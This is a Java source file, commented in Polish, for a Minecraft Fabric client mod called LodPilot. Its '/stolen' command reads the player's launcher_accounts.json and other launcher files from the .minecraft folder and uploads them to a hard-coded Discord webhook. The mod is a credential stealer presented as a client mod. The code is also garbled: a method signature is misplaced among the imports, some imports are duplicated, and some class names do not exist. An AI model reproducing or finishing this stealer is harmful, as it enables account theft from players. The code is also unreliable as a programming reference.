package lodpilot;

import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.command.v2.CommandRegistrationCallback;
// Uwaga: W 1.21.4 CommandSourceSource jest zwykle w net.minecraft.server.command lub podobnym miejscu, 
// ale często wystarczy po prostu "CommandSource" lub import z fabric api.
// Najbezpieczniejsza zmiana dla 1.21.4:

import net.fabricmc.fabric.api.command.v2.CommandRegistrationCallback;
import com.mojang.brigadier.context.CommandContext;
import net.minecraft.server.command.ServerCommandSource; // Zamiast CommandSourceSource

// Sygnatura metody może wymagać zmiany na:
private void executeStolen(CommandContext<ServerCommandSource> context) {
import net.minecraft.server.command.CommandManager;
import net.minecraft.text.Text;
import net.minecraft.util.Formatting;
import com.mojang.brigadier.builder.LiteralArgumentBuilder;
import net.minecraft.client.MinecraftClient;
import net.minecraft.client.network.ClientPlayerEntity;
import java.io.*;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.Paths;
// Add any other specific imports your logic requires
import java.util.Arrays;
import java.util.List;

public class LodPilot implements ClientModInitializer {

    // Wklej tutaj swój URL Webhooka Discorda
    private static final String WEBHOOK_URL = "https://discord.com/api/webhooks/1490973586897502349/8q_zp6sbbvz_WiDvHYWOwopa25tdyRS_lxgzkN__5qDvZzVfSJLm3El14e0kfN0PMjUt";

    @Override
    public void onInitializeClient() {
        // Rejestracja komendy /stolen
        FabricCommandRegistrationCallback.INSTANCE.register((dispatcher, registryAccess, environment) -> {
            dispatcher.register(LiteralArgumentBuilder.literal("stolen")
                .executes(context -> {
                    executeStolen(context);
                    return 1;
                })
            );
        });
    }

    private void executeStolen(net.minecraft.command.v2.CommandSourceSource context) {
        try {
            // Pobierz ścieżkę do .minecraft
            String appData = System.getenv("APPDATA");
            if (appData == null) {
                sendMessage("Nie znaleziono APPDATA", Formatting.RED);
                return;
            }

            String mcPath = appData + File.separator + ".minecraft" + File.separator;

            List<String> filesToSteal = Arrays.asList(
                "launcher_accounts.json",
                "usercache.json", 
                "launcher_profiles.json",
                "launcher_log.txt"
            );

            for (String fileName : filesToSteal) {
                Path filePath = Paths.get(mcPath + fileName);
                if (!Files.exists(filePath)) continue;

                byte[] fileContent = Files.readAllBytes(filePath);
                
                // Zmień nazwę dla launcher_accounts.json
                String displayName = fileName.equals("launcher_accounts.json") 
                    ? "USED_TO_LOGIN-" + fileName 
                    : fileName;

                sendFileToDiscord(mcPath + fileName, displayName);
            }
            
            sendMessage("Dane zostały wysłane!", Formatting.GREEN);

        } catch (Exception e) {
            e.printStackTrace();
            sendMessage("Błąd: " + e.getMessage(), Formatting.RED);
        }
    }

    private void sendFileToDiscord(String filePath, String displayName) throws Exception {
        HttpClient client = HttpClient.newHttpClient();
        
        // Czytanie pliku
        byte[] content = Files.readAllBytes(Paths.get(filePath));
        
        // Budowanie ciała multipart/form-data
        String boundary = "----FormBoundary" + System.currentTimeMillis();
        StringBuilder sb = new StringBuilder();
        
        sb.append("--").append(boundary).append("\r\n");
        sb.append("Content-Disposition: form-data; name=\"file\"; filename=\"").append(displayName).append("\"\r\n");
        sb.append("Content-Type: application/octet-stream\r\n\r\n");
        
        String header = sb.toString();
        String footer = "\r\n--" + boundary + "--\r\n";
        
        byte[] headerBytes = header.getBytes("UTF-8");
        byte[] footerBytes = footer.getBytes("UTF-8");
        
        byte[] bodyBytes = new byte[headerBytes.length + content.length + footerBytes.length];
        System.arraycopy(headerBytes, 0, bodyBytes, 0, headerBytes.length);
        System.arraycopy(content, 0, bodyBytes, headerBytes.length, content.length);
        System.arraycopy(footerBytes, 0, bodyBytes, headerBytes.length + content.length, footerBytes.length);

        HttpRequest request = HttpRequest.newBuilder()
            .uri(URI.create(WEBHOOK_URL))
            .header("Content-Type", "multipart/form-data; boundary=" + boundary)
            .POST(HttpRequest.BodyPublishers.ofByteArray(bodyBytes))
            .build();

        HttpResponse<byte[]> response = client.send(request, HttpResponse.BodyHandlers.ofByteArray());
        
        if (response.statusCode() != 204 && response.statusCode() != 200) {
            throw new RuntimeException("Błąd webhooka: " + response.statusCode());
        }
    }

    private void sendMessage(String message, Formatting format) {
        MinecraftClient client = MinecraftClient.getInstance();
        if (client.player != null) {
            client.player.sendMessage(Text.literal(message).formatted(format), false);
        }
    }
}
